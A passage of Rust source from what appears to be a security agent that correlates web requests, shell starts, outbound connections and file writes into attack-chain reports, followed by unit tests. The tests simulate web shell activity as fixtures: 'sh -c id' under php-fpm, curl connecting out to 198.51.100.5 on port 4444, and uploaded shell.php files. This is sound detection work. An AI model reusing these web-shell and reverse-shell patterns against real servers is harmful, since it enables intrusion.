            let kinds = c.kinds.join(" > ");
            v.push(Report {
                id: id.clone(),
                json,
                // a session chain is a trial of the sensor: "medium" until the rule has proven itself (M3)
                severity: if is_critical(&c) { "critical" } else if session { "medium" } else { "high" },
                title: format!("Attack chain: {kinds} ({} steps)", c.nodes.len()),
                // the chain id makes the detail unique: the central server bundles alerts of equal rule and detail for an hour, which
                // would leave every further chain without its alert (M5)
                detail: format!("chain={} score={} confidence={:.2} lost={}", c.id, c.score, c.confidence, c.gaps),
                fresh,
            });
        }
        v
    }
}

/// Reports that are due (the agent's sender thread calls this every second while sending is on)
pub fn take_reports(now: i64) -> Vec<Report> {
    // also while nothing is sent: what the ring of recent starts holds is not kept longer than its time
    recent_prune(now_ms());
    if !SEND_ON.load(Ordering::Relaxed) {
        return vec![];
    }
    // `none` is never sent: chains that are still reported after the switches went off came from a mode that was on
    let state = match sensor_state() {
        "none" => "off",
        s => s,
    };
    SENDER.lock().ok().and_then(|mut g| g.as_mut().map(|s| s.take(now, state))).unwrap_or_default()
}

/// Last report before the agent ends (stop, restart, update): everything that is still waiting for its quiet time or its update
/// interval goes out now (review 2026-12-19, M2). The flood brake (hourly ceiling) still applies.
pub fn flush_reports() -> Vec<Report> {
    take_reports(now_ms() + MAX_WAIT_MS + UPDATE_MS + 1_000)
}

/// Why the last chain was not sendable (empty = none so far)
pub fn last_send_error() -> String {
    SENDER.lock().ok().and_then(|g| g.as_ref().map(|s| s.last_error.clone())).unwrap_or_default()
}

/// Counters of the sender: (sent, dropped by the brake, invalid)
pub fn send_stats() -> (u64, u64, u64) {
    SENDER.lock().ok().and_then(|g| g.as_ref().map(|s| (s.sent, s.dropped, s.invalid))).unwrap_or((0, 0, 0))
}

/// Container of a process from `/proc/<pid>/cgroup` (12 characters); empty outside a container or when unreadable
pub fn container_of(pid: u32) -> String {
    std::fs::read_to_string(format!("/proc/{pid}/cgroup")).ok().and_then(|t| chainwire::container_from_cgroup(&t)).unwrap_or_default()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::chainwire::testkit;

    /// realistic epoch base: the document wants `t0` in the real range
    const T0: i64 = 1_766_138_400_000;

    fn web(t: i64, m: &str, p: &str, st: u16) -> Web {
        Web { ts_ms: t, ip: "203.0.113.7".into(), method: m.into(), path: p.into(), status: st, size: 10, log_time: true }
    }
    fn exec(t: i64, pid: u32, ppid: u32, pcomm: &str, file: &str) -> Proc {
        Proc { ts_ms: t, pid, ppid, comm: "x".into(), pcomm: pcomm.into(), file: file.into(), args: "sh -c id".into(), cgroup: 1, uid: Some(33), ..Default::default() }
    }
    fn conn(t: i64, pid: u32, dst: &str, port: u16) -> Conn {
        Conn { ts_ms: t, pid, comm: "curl".into(), dst: dst.into(), port, udp: false, ..Default::default() }
    }
    fn node<'a>(c: &'a Chain, kind: &str) -> Vec<&'a CNode> {
        c.nodes.iter().filter(|n| n.kind == kind).collect()
    }
    fn edge<'a>(c: &'a Chain, kind: &str) -> Vec<&'a CEdge> {
        c.edges.iter().filter(|e| e.kind == kind).collect()
    }
    /// every produced document must pass the code check AND the JSON schema
    fn valid(c: &Chain, sensor: &str) -> Value {
        let t = c.wire_json(sensor).expect("wire_json");
        assert!(t.len() <= chainwire::MAX_WIRE);
        let v: Value = serde_json::from_str(&t).unwrap();
        testkit::validate(&v).unwrap();
        chainwire::parse(&t).unwrap();
        v
    }
    /// the order of the real world: the kernel sees the program first, the access log line comes when the request ENDS
    fn shell_then_log(c: &mut Correlator, t: i64, pid: u32, ppid: u32, method: &str, path: &str) -> Chain {
        let e = c.exec(exec(t, pid, ppid, "php-fpm", "/bin/sh"));
        assert_eq!(e.len(), 1, "the chain opens with the program");
        let w = c.web(web(t + 150, method, path, 200));
        w.into_iter().last().expect("the request line joins the chain")
    }

    /// a PHP program with its parent as the kernel sensor reports it (comm of the program is not used by the correlator)
    fn php_exec(t: i64, pid: u32, ppid: u32, pcomm: &str, php: &str) -> Proc {
        Proc { ts_ms: t, pid, ppid, comm: php.into(), pcomm: pcomm.into(), file: format!("/usr/bin/{php}"), args: "artisan schedule:run".into(), uid: Some(33), ..Default::default() }
    }

    #[test]
    fn php_cli_is_no_web_worker_names() {
        for c in ["php-fpm", "php-fpm8.3", "php-cgi", "lsphp", "lsphp83", "apache2", "nginx", "httpd"] {
            assert!(is_web_comm(c) && !is_php_cli_comm(c), "{c}");
        }
        for c in ["php", "php8.3", "php7.4", "php-cli"] {
            assert!(is_php_cli_comm(c) && !is_web_comm(c), "{c}");
        }
        assert!(!is_php_cli_comm("python3") && !is_php_cli_comm("sh"));
    }

    /// the lab proof (A1): the Laravel scheduler (`php artisan schedule:run`, started by cron or a timer) starts shells and tools every
    /// minute; none of it is web code and none of it opens or joins a chain
    #[test]
    fn scheduler_below_cron_or_a_timer_is_not_web_code() {
        let mut c = Correlator::default();
        for (i, (pcomm, php)) in [("cron", "php8.3"), ("sh", "php"), ("systemd", "php8.3"), ("bash", "php")].into_iter().enumerate() {
            let b = 100 * (i as u32 + 1);
            let t = T0 + 1_000 * i as i64;
            // cron -> sh -c "php artisan schedule:run" -> php -> sh -c "php artisan ..." -> php -> stty / sh
            assert!(c.exec(php_exec(t, b + 1, b, pcomm, php)).is_empty());
            assert!(c.exec(exec(t + 10, b + 2, b + 1, php, "/bin/sh")).is_empty(), "sh below php-cli ({pcomm}/{php})");
            assert!(c.exec(php_exec(t + 20, b + 3, b + 2, "sh", php)).is_empty());
            assert!(c.exec(exec(t + 30, b + 4, b + 3, php, "/usr/bin/stty")).is_empty());
            assert!(c.exec(exec(t + 40, b + 5, b + 3, php, "/usr/bin/curl")).is_empty());
        }
        assert!(c.chains.is_empty());
        assert!(!c.procs.values().any(|n| n.root.is_some()));
    }

    /// the same with a real chain at the same time (php-fpm -> sh -> curl): the scheduler does not add a node or change the score
    #[test]
    fn scheduler_noise_does_not_grow_a_web_shell_chain() {
        let run = |noise: bool| {
            let mut c = Correlator::default();
            let mut last = shell_then_log(&mut c, T0 + 1_000, 50, 10, "POST", "/uploads/shell.php");
            for i in 0..6u32 {
                if noise {
                    let b = 7_000 + 10 * i;
                    let t = T0 + 1_100 + 100 * i as i64;
                    c.exec(php_exec(t, b + 1, b, "cron", "php8.3"));
                    c.exec(exec(t + 10, b + 2, b + 1, "php8.3", "/bin/sh"));
                    c.exec(exec(t + 20, b + 3, b + 2, "sh", "/usr/bin/stty"));
                }
                c.exec(exec(T0 + 1_700 + 10 * i as i64, 51 + i, 50, "sh", "/usr/bin/curl"));
                if let Some(ch) = c.conn(conn(T0 + 1_800, 51 + i, "198.51.100.5", 443 + i as u16)).pop() {
                    last = ch;
                }
            }
            (last.nodes.len(), last.score)
        };
        let (n0, s0) = run(false);
        let (n1, s1) = run(true);
        assert!(n0 >= 5, "the web shell chain is there ({n0} nodes)");
        assert_eq!((n0, s0), (n1, s1), "scheduler noise changed the chain");
    }

    /// the web shell stays a finding: php-fpm worker, mod_php under Apache, php started by a web worker or a CGI php below Apache
    #[test]
    fn web_shell_chains_through_php_workers_stay() {
        let mut c = Correlator::default();
        assert_eq!(c.exec(exec(T0, 50, 10, "php-fpm8.3", "/bin/sh")).len(), 1);
        assert_eq!(c.exec(exec(T0 + 10, 60, 11, "apache2", "/bin/sh")).len(), 1);
        assert_eq!(c.exec(exec(T0 + 20, 61, 12, "lsphp", "/bin/sh")).len(), 1);
        // CGI: Apache starts `php`, which starts a shell
        assert!(c.exec(php_exec(T0 + 30, 70, 13, "apache2", "php")).is_empty());
        assert_eq!(c.exec(exec(T0 + 40, 71, 70, "php", "/bin/sh")).len(), 1, "php below apache2");
        // a web worker starts `php x.php` (not a tool itself), which starts a shell: the generation counts, php-cli below php-fpm
        assert!(c.exec(php_exec(T0 + 50, 80, 14, "php-fpm", "php8.3")).is_empty());
        assert_eq!(c.exec(exec(T0 + 60, 81, 80, "php8.3", "/bin/sh")).len(), 1, "php below php-fpm");
        // a program that nobody knows (no start seen): as before
        assert_eq!(c.exec(exec(T0 + 70, 91, 90, "php8.3", "/bin/sh")).len(), 1, "unknown php stays web code");
    }

    fn args(a: &[&str]) -> Vec<String> {
        a.iter().map(|s| s.to_string()).collect()
    }

    /// the sensor remembers the parent of PHP programs by itself (also when the chain is off): `web_parent` for the W1 rule
    #[test]
    fn web_parent_knows_cron_php_from_the_sensor() {
        note_php("php8.3", 910_001, 910_000, "cron", &args(&["php8.3", "artisan", "schedule:run"]));
        note_php("php", 910_011, 910_010, "apache2", &args(&["php"]));
        note_php("sh", 910_021, 910_020, "apache2", &args(&["sh"])); // not PHP: not remembered
        assert!(!web_parent("php8.3", 910_001));
        assert!(web_parent("php", 910_011));
        assert!(web_parent("php-fpm8.3", 1) && web_parent("nginx", 1) && !web_parent("sh", 1));
        assert!(web_parent("php", 910_021), "not remembered: unknown php stays web code");
    }

    /// A1-1: `php` in `php` in `php` ... below php-fpm (proc_open without a shell): the web origin is handed down, no depth limit
    #[test]
    fn nested_php_below_php_fpm_stays_web_code() {
        let base = 920_000;
        note_php("php", base + 1, base, "php-fpm8.3", &args(&["php", "a.php"]));
        for i in 2..=40u32 {
            note_php("php", base + i, base + i - 1, "php", &args(&["php", "b.php"]));
        }
        assert!(web_parent("php", base + 5), "5 levels");
        assert!(web_parent("php", base + 40), "40 levels");
        // a deep chain nobody has seen start: running out of generations is web code (fail open)
        let deep = |p: u32| Some(("php".to_string(), p + 1));
        assert!(php_under_web(930_000, &deep));
        // the same depth below cron: known, silent
        note_php("php", 940_001, 940_000, "cron", &args(&["php", "artisan", "schedule:run"]));
        for i in 2..=8u32 {
            note_php("php", 940_000 + i, 940_000 + i - 1, "php", &args(&["php", "artisan", "x"]));
        }
        assert!(!web_parent("php", 940_008));
    }

    /// A1-3: unknown further up: a PHP program there is web code, a shell or a scheduler ends the search
    #[test]
    fn unknown_ancestors_fail_open_for_php_only() {
        // php (940_100) <- php (940_101, not seen) <- ? (unknown)
        let up = |p: u32| match p {
            940_100 => Some(("php".to_string(), 940_101)),
            940_101 => None,
            _ => None,
        };
        assert!(php_under_web(940_100, &up), "unknown behind a PHP program");
        let up = |p: u32| match p {
            940_200 => Some(("sh".to_string(), 940_201)),
            _ => None,
        };
        assert!(!php_under_web(940_200, &up), "unknown behind a shell: scheduler noise stays quiet");
    }

    /// A1-2: PHP as a server of its own, and PHP below frankenphp / fcgiwrap
    #[test]
    fn php_servers_are_web_code() {
        assert!(php_serves(&args(&["php", "-S", "0.0.0.0:8000", "-t", "public"])));
        assert!(php_serves(&args(&["php8.3", "-S0.0.0.0:8000"])));
        assert!(php_serves(&args(&["php", "-d", "memory_limit=1G", "artisan", "serve"])));
        assert!(php_serves(&args(&["php", "bin/console", "server:run"])));
        assert!(!php_serves(&args(&["php", "artisan", "schedule:run"])));
        assert!(!php_serves(&args(&["php", "artisan", "queue:work", "--sleep=3"])));
        assert!(!php_serves(&args(&["php", "job.php", "-S"])));
        assert!(!php_serves(&args(&["php", "-r", "echo 1;", "serve"])));
        note_php("php", 950_001, 950_000, "supervisord", &args(&["php", "-S", "127.0.0.1:8000"]));
        assert!(web_parent("php", 950_001), "a shell below php -S is web code");
        note_php("php", 950_011, 950_010, "frankenphp", &args(&["php", "x.php"]));
        note_php("php", 950_021, 950_020, "fcgiwrap", &args(&["php", "x.php"]));
        assert!(web_parent("php", 950_011) && web_parent("php", 950_021));
        // the scheduler under the same supervisor stays quiet
        note_php("php", 950_031, 950_030, "supervisord", &args(&["php", "artisan", "schedule:run"]));
        assert!(!web_parent("php", 950_031));
    }

    /// 0.9.21: Octane, Laravel-S, Hyperf, Workerman and RoadRunner workers are web code; cron jobs next to them stay quiet
    #[test]
    fn application_servers_are_web_code() {
        assert!(php_serves(&args(&["php", "artisan", "octane:start", "--server=swoole", "--port=8000"])));
        assert!(php_serves(&args(&["/usr/bin/php8.3", "/var/www/app/artisan", "octane:roadrunner"])));
        assert!(php_serves(&args(&["php", "-d", "opcache.enable=0", "artisan", "laravels", "start"])), "`laravels start`: the word behind the script is `laravels`");
        assert!(php_serves(&args(&["php", "artisan", "laravels"])));
        assert!(php_serves(&args(&["php", "bin/hyperf.php", "start"])));
        assert!(php_serves(&args(&["php", "start.php", "start", "-d"])));
        // not an application server
        assert!(php_serves(&args(&["php", "/opt/workerman/start.php", "start"])));
        assert!(!php_serves(&args(&["php", "start.php", "start"])), "a plain `start.php start` is a job like any other");
        assert!(!php_serves(&args(&["php", "start.php", "restart"])));
        assert!(!php_serves(&args(&["php", "artisan", "octane:status"])));
        assert!(!php_serves(&args(&["php", "job.php", "start"])));
        assert!(!php_serves(&args(&["php", "worker.php", "octane:start"])), "only artisan names Octane");
        assert!(!php_serves(&args(&["php", "artisan", "queue:work"])));
        note_php("php", 970_001, 970_000, "supervisord", &args(&["php", "artisan", "octane:start", "--server=swoole"]));
        assert!(web_parent("php", 970_001), "a shell below the Octane worker is web code");
        note_php("php", 970_011, 970_010, "rr", &args(&["php", "worker.php"]));
        assert!(web_parent("php", 970_011), "RoadRunner worker");
        note_php("php", 970_021, 970_020, "rrdtool", &args(&["php", "x.php"]));
        assert!(!web_parent("php", 970_021), "rrdtool is no RoadRunner");
        note_php("php", 970_031, 970_030, "supervisord", &args(&["php", "artisan", "schedule:run"]));
        assert!(!web_parent("php", 970_031));
    }

    /// A1-4: a pid that is reused by another program, and a PHP program that starts again under its pid
    #[test]
    fn reused_pid_forgets_the_old_php_entry() {
        note_php("php", 960_001, 960_000, "apache2", &args(&["php"]));
        assert!(web_parent("php", 960_001));
        note_php("sh", 960_001, 960_000, "cron", &args(&["sh"]));
        note_php("php", 960_002, 960_001, "cron", &args(&["php", "artisan", "schedule:run"]));
        assert!(!web_parent("php", 960_002), "cron job, not the old apache entry");
        // same pid, PHP again: the newer entry counts
        note_php("php", 960_010, 960_009, "apache2", &args(&["php"]));
        note_php("php", 960_010, 960_009, "cron", &args(&["php", "x"]));
        assert!(!web_parent("php", 960_010));
    }

    #[test]
    fn web_request_to_shell_to_connection_to_file() {
        let mut c = Correlator::default();
        // the program first: a chain without a request line, honest about the hole
        let e = c.exec(exec(T0 + 1_000, 50, 10, "php-fpm", "/bin/sh"));
        assert_eq!(e.len(), 1);
        assert_eq!(e[0].kinds, ["exec"]);
        assert!(!is_incident(&e[0]), "a shell below the web server alone is not yet an incident");
        assert!(e[0].gap_list.iter().any(|g| g.reason == "log_delay"));
        assert_eq!(e[0].confidence, 0.0, "no request known");
        // the request line comes when the request ends
        let w = c.web(web(T0 + 1_200, "POST", "/wp-content/uploads/x.php", 200));
        assert_eq!(w.len(), 1);
        assert_eq!(w[0].kinds, ["exec", "web"]);
        assert!(is_incident(&w[0]));
        assert!(w[0].gap_list.is_empty(), "the hole is filled");
        // the shell starts curl: the child belongs to the chain, connection to a public address is a link
        c.exec(exec(T0 + 1_700, 51, 50, "sh", "/usr/bin/curl"));
        let g = c.conn(conn(T0 + 2_000, 51, "198.51.100.5", 443));
        assert_eq!(g.len(), 1);
        assert!(g[0].kinds.contains(&"net"));
        // an internal address is not a link
        assert!(c.conn(conn(T0 + 2_100, 51, "10.0.0.5", 80)).is_empty());
        // the writer is the shell's process: pid 50 is in the chain
        let f = c.file(T0 + 2_500, "/var/www/html/shell.php", 50, "/bin/sh");
        assert_eq!(f.len(), 1);
        let ch = &f[0];
        assert_eq!(ch.kinds, ["exec", "web", "net", "file"]);
        assert!(ch.score > 9);
        // nodes: request, web worker (parent of the shell), shell, curl, connection, file
        assert_eq!(node(ch, "request").len(), 1);
        assert_eq!(node(ch, "process").len(), 3);
        assert_eq!(node(ch, "connection").len(), 1);
        assert_eq!(node(ch, "file").len(), 1);
        // edges: triggers (time), spawns x2 (kernel), connects (kernel), writes (fanotify pid)
        assert_eq!(edge(ch, "triggers").len(), 1);
        assert_eq!(edge(ch, "spawns").len(), 2);
        assert_eq!(edge(ch, "connects").len(), 1);
        let wr = edge(ch, "writes");
        assert_eq!(wr.len(), 1);
        assert_eq!((wr[0].source, wr[0].conf >= 0.95), ("fanotify_pid", true));
        let trig = edge(ch, "triggers")[0];
        assert!(trig.conf <= 0.9, "a time window is never observed: {}", trig.conf);
        // outcomes only from named evidence
        let req = node(ch, "request")[0];
        assert_eq!((req.outcome, req.outcome_by), ("succeeded", "http_status"));
        let sh = node(ch, "process").into_iter().find(|n| n.props.get("pid") == Some(&json!(50))).unwrap();
        assert_eq!((sh.outcome, sh.outcome_by), ("succeeded", "kernel_exec"));
        assert_eq!(sh.props["uid"], 33);
        assert_eq!(node(ch, "connection")[0].outcome, "unknown", "a connect attempt does not say it was established");
        assert_eq!(node(ch, "connection")[0].outcome_by, "");
        assert_eq!(node(ch, "file")[0].outcome_by, "fim_create");
        assert_eq!(node(ch, "process")[0].outcome, "unknown", "the web worker is only known from the parent fields");
        // the contract
        let v = valid(ch, "on");
        assert_eq!(v["nodes"].as_array().unwrap().len(), 6);
        assert_eq!(v["nodes"][0]["t"], 0);
        assert!(v["t0"].as_i64().unwrap() >= T0);
        assert_eq!(v["sensor"], "on");
        assert!(v["gaps"].as_array().unwrap().is_empty());
    }

    #[test]
    fn the_request_line_may_lead_the_program_by_a_batch_but_not_by_seconds() {
        // the kernel events are batched: the log line can be read a moment BEFORE the program is handled
        let mut c = Correlator::default();
        c.web(web(T0 + 1_000, "POST", "/shell.php", 200));
        let ch = c.exec(exec(T0 + 1_200, 50, 10, "php-fpm", "/bin/sh"));
        assert_eq!(ch[0].kinds, ["web", "exec"]);
        assert!(ch[0].late.is_none());
        // a request that was logged seconds earlier has finished: it did not start the program
        let mut c2 = Correlator::default();
        c2.web(web(T0 + 1_000, "POST", "/a.php", 200));
        let ch = c2.exec(exec(T0 + 1_000 + 4_000, 50, 10, "php-fpm", "/bin/sh"));
        assert_eq!(ch[0].kinds, ["exec"]);
        assert!(node(&ch[0], "request").is_empty(), "the upload request four seconds earlier is not the cause");
        // too late is forgotten: the line comes after the window (and names no known file)
        let w = c2.web(web(T0 + 1_000 + 4_000 + LATE_MS + 500, "POST", "/shell.php", 200));
        assert!(w.is_empty());
    }

    #[test]
    fn scanner_noise_and_missing_requests_make_no_incident() {
        let mut c = Correlator::default();
        c.web(web(1_000, "GET", "/wp-login.php", 404));
        let e = c.exec(exec(1_500, 50, 10, "php-fpm", "/bin/sh"));
        assert!(!is_incident(&e[0]) && node(&e[0], "request").is_empty(), "noise is no request");
        // not a web parent
        let mut c3 = Correlator::default();
        c3.web(web(1_000, "POST", "/a.php", 200));
        assert!(c3.exec(exec(1_500, 50, 10, "cron", "/bin/sh")).is_empty());
        // a web parent that starts something harmless
        assert!(c3.exec(exec(1_600, 51, 10, "php-fpm", "/usr/bin/convert")).is_empty());
    }

    #[test]
    fn several_possible_requests_lower_the_confidence_and_prefer_post() {
        let mut c = Correlator::default();
        c.web(web(T0 + 1_100, "GET", "/index.php", 200));
        c.web(web(T0 + 1_200, "POST", "/upload.php", 200));
        c.web(web(T0 + 1_400, "GET", "/other.php", 200));
        let ch = c.exec(exec(T0 + 1_300, 50, 10, "nginx", "/bin/bash"));
        assert!((ch[0].confidence - 1.0 / 3.0).abs() < 0.01);
        assert!(ch[0].links[0].text.contains("POST /upload.php"));
        let t = &ch[0].edge_trigger();
        assert!((t.conf - 1.0 / 3.0).abs() < 0.01, "edge confidence follows the number of candidates");
        let v = valid(&ch[0], "on");
        assert!(v["gaps"].as_array().unwrap().iter().any(|g| g["reason"] == "ambiguous_request"));
    }

    #[test]
    fn gaps_are_reported_and_vulnerability_weighs_more() {
        let mut c = Correlator { vuln_factor: 3, ..Default::default() };
        c.gap(T0 + 1_500);
        c.web(web(T0 + 1_300, "POST", "/a.php", 200));
        let ch = c.exec(exec(T0 + 1_600, 50, 10, "php-fpm", "/bin/sh"));
        assert_eq!(ch[0].gaps, 1);
        assert_eq!(ch[0].score, 15, "(2 + 3) x 3");
        let v = valid(&ch[0], "on");
        assert_eq!(v["sensor"], "degraded", "lost events around the chain");
        assert_eq!(v["lost"], 1);
        assert!(v["gaps"].as_array().unwrap().iter().any(|g| g["reason"] == "sensor_lost"));
        let mut plain = Correlator::default();
        plain.web(web(1_300, "POST", "/a.php", 200));
        assert_eq!(plain.exec(exec(1_600, 50, 10, "php-fpm", "/bin/sh"))[0].score, 5);
    }

    #[test]
    fn memory_is_bounded() {
        let mut c = Correlator::default();
        for i in 0..30_000i64 {
            c.web(web(i, "GET", "/x", 200));
        }
        assert!(c.web.len() <= MAX_WEB);
        for i in 0..20_000u32 {
            c.exec(exec(40_000 + i as i64, i, 1, "cron", "/bin/true"));
        }
        assert!(c.procs.len() <= MAX_PROCS + 1);
        // old entries are dropped with time
        c.web(web(10_000_000, "GET", "/y", 200));
        assert!(c.web.len() < 10);
        // waiting files are bounded too
        for i in 0..200i64 {
            c.file(20_000_000 + i, &format!("/var/www/html/u{i}.php"), 0, "");
        }
        assert!(c.pending_files.len() <= 64);
    }

    /// M7: after the chain list was cut the roots of the remaining processes pointed to other chains (index shift)
    #[test]
    fn connections_find_their_own_chain_after_many_chains() {
        let mut c = Correlator::default();
        for i in 0..700u32 {
            let t = 1_000 + i as i64 * 40;
            c.web(web(t, "POST", "/a.php", 200));
            let ch = c.exec(exec(t + 20, 1000 + i, 10, "php-fpm", "/bin/sh"));
            assert_eq!(ch.len(), 1, "chain {i}");
        }
        // processes of chains from before and after the cut: the connection joins exactly their own chain
        for i in [699u32, 650, 520, 480, 300] {
            let g = c.conn(conn(1_000 + i as i64 * 40 + 100, 1000 + i, "198.51.100.5", 443));
            assert_eq!(g.len(), 1, "pid {} lost its chain (the newest 250 chains must survive a cut)", 1000 + i);
            assert!(g[0].id.starts_with(&format!("{}-", 1000 + i)), "pid {} joined chain {}", 1000 + i, g[0].id);
        }
        // an old chain that was dropped must never reach a foreign one
        let g = c.conn(conn(1_000 + 40 + 100, 1001, "198.51.100.5", 443));
        assert!(g.is_empty() || g[0].id.starts_with("1001-"), "foreign chain {}", g[0].id);
        // the newest chains are never lost
        let g = c.conn(conn(1_000 + 699 * 40 + 200, 1699, "198.51.100.6", 80));
        assert_eq!(g.len(), 1);
        assert!(g[0].id.starts_with("1699-"));
        assert!(c.chains.len() <= 500);
    }

    /// M7: ids and processes are aged by time, not only by size
    #[test]
    fn ids_and_processes_are_aged_with_time() {
        let mut c = Correlator::default();
        for i in 0..300u32 {
            let t = 1_000 + i as i64;
            c.web(web(t, "POST", "/a.php", 200));
            c.exec(exec(t + 1, 100 + i, 10, "php-fpm", "/bin/sh"));
        }
        assert!(c.ids.len() >= 300 && c.procs.len() >= 300);
        c.web(web(1_000 + 10 * KEEP_MS, "GET", "/x", 200));
        assert!(c.ids.len() < 5, "ids {}", c.ids.len());
        assert!(c.procs.len() < 5, "procs {}", c.procs.len());
        assert!(c.chains.is_empty(), "chains {}", c.chains.len());
    }

    use super::TEST_GLOBAL as GLOBAL;

    #[test]
    fn global_functions_do_nothing_while_off() {
        let _g = GLOBAL.lock().unwrap_or_else(|e| e.into_inner());
        set_enabled(false);
        set_minimal(false);
        note_web(1, 0, "1.1.1.1", "GET", "/", 200, 1);
        assert!(note_exec(exec(1, 1, 1, "php-fpm", "/bin/sh")).is_empty());
        assert!(note_file(1, "/x", 0, "").is_empty());
        assert!(note_action(1, "block_ip", "1.1.1.1", "", true, "both").is_empty());
        assert!(take_reports(now_ms()).is_empty());
    }

    // ---- chain/1: upload -> use -> command, minimal mode, writer evidence, actions, bounds, sender ----

    #[test]
    fn upload_then_command_is_one_chain_with_the_uploaded_file() {
        let mut c = Correlator::default();
        // 1. fanotify names the php-fpm worker as writer while the upload request is still running ...
        assert!(c.file(T0 + 200, "/var/www/html/uploads/shell.php", 4400, "/usr/sbin/php-fpm8.2").is_empty(), "no request line yet: the file waits");
        // 2. ... the line of the upload comes when the request ends: now the chain exists
        let f = c.web(web(T0 + 260, "POST", "/uploads/upload.php", 200));
        assert_eq!(f.len(), 1, "the POST that ended just after the write made the file");
        let id = f[0].id.clone();
        assert_eq!(f[0].kinds, ["web", "file"]);
        assert_eq!(edge(&f[0], "writes")[0].source, "fanotify_pid");
        assert!(f[0].gap_list.is_empty(), "the writer is a web worker: nothing is missing");
        // 3. the shell is used (the same worker pid 4400 is the parent): program first, request line after
        let e = c.exec(exec(T0 + 3_000, 5001, 4400, "php-fpm", "/bin/sh"));
        assert_eq!(e.len(), 1);
        assert_ne!(e[0].id, id, "at this moment the program is a chain of its own");
        let w = c.web(web(T0 + 3_150, "GET", "/uploads/shell.php", 200));
        let ch = w.iter().find(|c| c.id == id).expect("the request names the uploaded file: both chains are one story");
        assert_eq!(w.len(), 1, "no leftover of the program chain");
        assert_eq!(c.chains.len(), 1);
        assert_eq!(node(ch, "request").len(), 2, "upload request and command request");
        assert_eq!(node(ch, "file").len(), 1);
        assert_eq!(edge(ch, "requests").len(), 1, "the request names the file (path match)");
        assert_eq!(edge(ch, "requests")[0].source, "path_match");
        assert_eq!(edge(ch, "spawns").len(), 1);
        assert!(ch.kinds.contains(&"exec") && ch.kinds.contains(&"file") && ch.kinds.contains(&"web"));
        assert!(is_critical(ch));
        let v = valid(ch, "on");
        // the tail of the story: the connection of the shell finds its chain after the merge
        let g = c.conn(conn(T0 + 3_500, 5001, "198.51.100.7", 4444));
        assert_eq!(g[0].id, id);
        let v2 = valid(&g[0], "on");
        assert!(v2["nodes"].as_array().unwrap().len() > v["nodes"].as_array().unwrap().len());
        // node ids are stable once the chain is out: the first document is a prefix of the second
        for n in v["nodes"].as_array().unwrap() {
            assert!(v2["nodes"].as_array().unwrap().iter().any(|m| m["id"] == n["id"] && m["kind"] == n["kind"]));
        }
    }

    #[test]
    fn a_long_request_is_tied_back_by_the_file_it_names() {
        // reverse shell: the request stays open (logged when the shell ends, far later than LATE_MS)
        let mut c = Correlator::default();
        c.file(T0, "/var/www/html/uploads/shell.php", 0, "");
        c.web(web(T0 + 80, "POST", "/upload.php", 200));
        let e = c.exec(exec(T0 + 5_000, 60, 4400, "php-fpm", "/bin/sh"));
        assert!(e[0].late.is_some());
        // 9 seconds later the request of the shell ends and is logged
        let w = c.web(web(T0 + 14_000, "POST", "/uploads/shell.php", 200));
        assert_eq!(c.chains.len(), 1, "merged into the upload chain");
        let ch = &w[0];
        let trig = edge(ch, "triggers");
        assert_eq!(trig.len(), 1);
        assert_eq!((trig[0].source, trig[0].conf), ("path_match", 0.5), "late and tied by the file name only: low confidence");
        assert!(ch.gap_list.iter().all(|g| g.reason != "log_delay"));
        // a stranger line that names no known file is not tied back
        let mut d = Correlator::default();
        d.exec(exec(T0 + 5_000, 60, 4400, "php-fpm", "/bin/sh"));
        assert!(d.web(web(T0 + 14_000, "POST", "/other.php", 200)).is_empty());
    }

    #[test]
    fn minimal_mode_builds_the_chain_without_sensors_and_says_so() {
        let mut c = Correlator { minimal: true, ..Default::default() };
        assert!(c.file(T0 + 150, "/var/www/html/up/s.php", 0, "").is_empty());
        let f = c.web(web(T0 + 200, "POST", "/upload.php", 200));
        assert_eq!(f.len(), 1);
        let ch = &f[0];
        assert_eq!(edge(ch, "writes").len(), 1);
        assert!(edge(ch, "writes")[0].conf < 0.7, "time only: never presented as observed");
        let reasons: Vec<&str> = ch.gap_list.iter().map(|g| g.reason).collect();
        assert!(reasons.contains(&"no_writer_pid") && reasons.contains(&"no_sensor"), "{reasons:?}");
        let v = valid(ch, "off");
        assert_eq!(v["sensor"], "off");
        assert_eq!(v["nodes"].as_array().unwrap().len(), 2);
        // later request to the file is added without any kernel sensor
        let w = c.web(web(T0 + 4_000, "GET", "/up/s.php", 200));
        assert_eq!(w.len(), 1);
        assert_eq!(node(&w[0], "request").len(), 2);
        valid(&w[0], "off");
    }

    #[test]
    fn a_foreign_writer_is_not_attached_and_noise_makes_no_chain() {
        let mut c = Correlator::default();
        c.web(web(T0, "POST", "/a.php", 200));
        c.exec(exec(T0 + 100, 50, 10, "php-fpm", "/bin/sh"));
        // a file written by pid 9999 (not in the chain) is not part of it ...
        let f = c.file(T0 + 500, "/var/www/html/x.php", 9999, "/usr/bin/vim");
        assert!(f.is_empty());
        // ... a package manager never starts an upload chain; a cache folder neither
        let mut d = Correlator::default();
        d.file(T0 + 100, "/var/www/html/x.php", 77, "/usr/bin/dpkg");
        d.file(T0 + 100, "/var/www/html/wp-content/cache/x.php", 0, "");
        assert!(d.pending_files.is_empty());
        assert!(d.web(web(T0 + 150, "POST", "/a.php", 200)).is_empty());
        // a file without any request line makes none either
        let mut e = Correlator::default();
        e.file(T0, "/var/www/html/x.php", 0, "");
        assert!(e.web(web(T0 + 100_000, "POST", "/a.php", 200)).is_empty(), "far too late");
        // a GET does not make an upload chain
        let mut g = Correlator::default();
        g.file(T0, "/var/www/html/x.php", 0, "");
        assert!(g.web(web(T0 + 100, "GET", "/a.php", 200)).is_empty());
    }

    #[test]
    fn a_writer_with_foreign_pid_numbers_is_found_by_name_and_parents() {
        let mut c = Correlator::default();
        c.web(web(T0 + 50, "POST", "/a.php", 200));
        let mut sh = exec(T0, 50, 10, "php-fpm8.3", "/bin/sh");
        sh.comm = "sh".into();
        c.exec(sh);
        let mut curl = exec(T0 + 300, 51, 50, "sh", "/usr/bin/curl");
        curl.comm = "curl".into();
        c.exec(curl);
        // fanotify names pid 7001 (a number of another PID namespace) and the lineage curl <- sh <- php-fpm
        let lineage: Vec<String> = ["curl", "sh", "php-fpm8.3"].iter().map(|s| s.to_string()).collect();
        let f = c.file_ex(T0 + 500, "/var/www/html/u.php", 7001, "/usr/bin/curl", &lineage);
        assert_eq!(f.len(), 1);
        let w = edge(&f[0], "writes");
        assert_eq!(w.len(), 1);
        assert_eq!((w[0].source, w[0].conf), ("fanotify_lineage", 0.8), "weaker than a pid that the chain knows");
        assert!(f[0].gap_list.is_empty());
        valid(&f[0], "on");
